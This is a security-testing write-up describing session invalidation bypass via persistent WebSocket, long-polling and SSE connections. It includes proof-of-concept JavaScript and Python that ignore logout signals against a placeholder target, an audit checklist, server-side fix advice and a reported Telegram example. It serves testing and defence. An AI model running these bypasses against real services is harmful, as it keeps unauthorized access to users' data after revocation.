# Session Invalidation Bypass via Persistent Connection

## Overview

Session invalidation enforced only at request/response layer. Persistent connections (WebSocket, long-polling, SSE) continue receiving pushed data after invalidation — server only checks session on new requests, not push channel.

Exploit: establish authenticated connection → trigger invalidation → keep open → receive data indefinitely.

## Indicators of Vulnerability

- App uses WebSockets, long-polling, SSE, or custom binary protocol for real-time updates
- Session invalidation signalled to client via message (e.g., `session_expired`) rather than enforced server-side on push channel
- Server revokes access only when client actively makes new RPC/HTTP request, not when passively receiving pushed data
- Official/reference client immediately closes connection on receiving invalidation signal — masking underlying server-side gap
- Custom/instrumented clients that ignore invalidation signal can continue receiving pushed data

## Exploitation Methodology

1. **Establish authenticated persistent connection** — Connect via WebSocket/long-poll/SSE using valid credentials. Confirm real-time updates arriving.
2. **Subscribe to target data channels** — Join channels, rooms, subscriptions, feeds of interest.
3. **Trigger session invalidation** — Explicit logout, password change, credential rotation, admin session revocation, account deletion.
4. **Ignore invalidation signal** — When server sends invalidation message, do not close connection. Suppress built-in handler in custom client.
5. **Continue receiving pushed data** — Passively collect updates.
6. **Document data received** — Log message content, sender IDs, timestamps, channel metadata.

## Example Requests and Responses

### WebSocket Session Invalidation Bypass

```javascript
const ws = new WebSocket('wss://target.example.com/realtime');

ws.onmessage = (event) => {
    const msg = JSON.parse(event.data);

    // Normally, a client should close on session_expired:
    // if (msg.type === 'session_expired') { ws.close(); return; }

    // Bypassing: ignore the invalidation signal, keep connection open
    console.log('Received:', JSON.stringify(msg));
};

ws.onopen = () => {
    ws.send(JSON.stringify({ type: 'auth', token: '<session_token>' }));
};

// After auth: trigger logout via separate HTTP call
// WebSocket handler suppresses session_expired close
// Pushed messages continue arriving
```

### Long-Polling Variant

```python
import requests
import threading

session = requests.Session()
headers = {'Authorization': 'Bearer <session_token>'}

def poll():
    while True:
        try:
            r = session.get(
                'https://target.example.com/api/poll',
                headers=headers,
                timeout=60
            )
            if r.status_code == 200:
                print('Received:', r.json())
            # Do NOT exit on 401 — keep long-poll connection alive
        except Exception:
            pass

t = threading.Thread(target=poll, daemon=True)
t.start()

requests.post('https://target.example.com/api/logout', headers=headers)
# If server continues returning 200 with pushed data after logout → vulnerable
```

### Vulnerable vs. Expected Behaviour

```
Expected:
  Client → [opens persistent connection, authenticates]
  Client → logout()
  Server → pushes session_invalidated / closes push channel
  Server → [no further updates]

Vulnerable:
  Client → [opens persistent connection, authenticates]
  Client → logout()
  Server → sends session_invalidated signal (but doesn't enforce server-side)
  Client → [ignores signal, keeps connection open]
  Server → [continues pushing new updates to terminated session]
```

### Auditing Custom Protocol Client

```python
# Check for:
# 1. Handler for session invalidation messages (on_session_expired, on_auth_error)
# 2. Does handler close persistent connection immediately?
#    MUST call ws.close() / disconnect() / stop_polling()
# 3. Does server enforce session state on push channel server-side?
#    Test: trigger logout, observe whether updates continue without new requests
# 4. Is there a heartbeat that would detect stale sessions?
#    A heartbeat returning 401 doesn't help if client ignores it

# Red flags:
# - Invalidation only communicated via client-interpretable message
# - Server-side enforcement only on new RPC/HTTP requests
# - Official client masks bug by always closing on signal
# - Long-lived connections survive session revocation in custom clients
```

## Validation

- After triggering session invalidation, confirm revocation by attempting new authenticated request → 401.
- On original persistent connection (no new requests), confirm pushed updates continue with full data content.
- Log received messages with content, sender IDs, timestamps, channel metadata.
- Show which data types affected (group messages, notifications, feeds) to characterize blast radius.

## Key Takeaways

- Session invalidation relying solely on client making new request is incomplete — server-side push channels must also terminate when session invalidated.
- Sending invalidation signal ≠ enforcing invalidation server-side: attacker-controlled client ignores any signal.
- Official client behaviour (closing obediently on signal) masks this bug class — requires testing with custom/instrumented clients bypassing built-in handlers.
- When auditing WebSocket/long-poll/SSE/streaming: verify session termination enforced on server's push channel, not only on new request handlers.
- Fix must be server-side: stop pushing data to connections associated with invalidated sessions regardless of client behaviour.
- New streaming features added without inheriting existing session enforcement logic from core framework are high-risk.

## Real-World Example

Telegram's MTProto: after `auth.logOut`, server continued pushing `UpdateNewChannelMessage` on existing TCP connection if client ignored `updatesTooLong` signal. Official Telegram clients always close on `updatesTooLong` — masked vulnerability. Custom client via Telethon could suppress handler and receive live channel/supergroup messages indefinitely after logout. Fixed server-side.
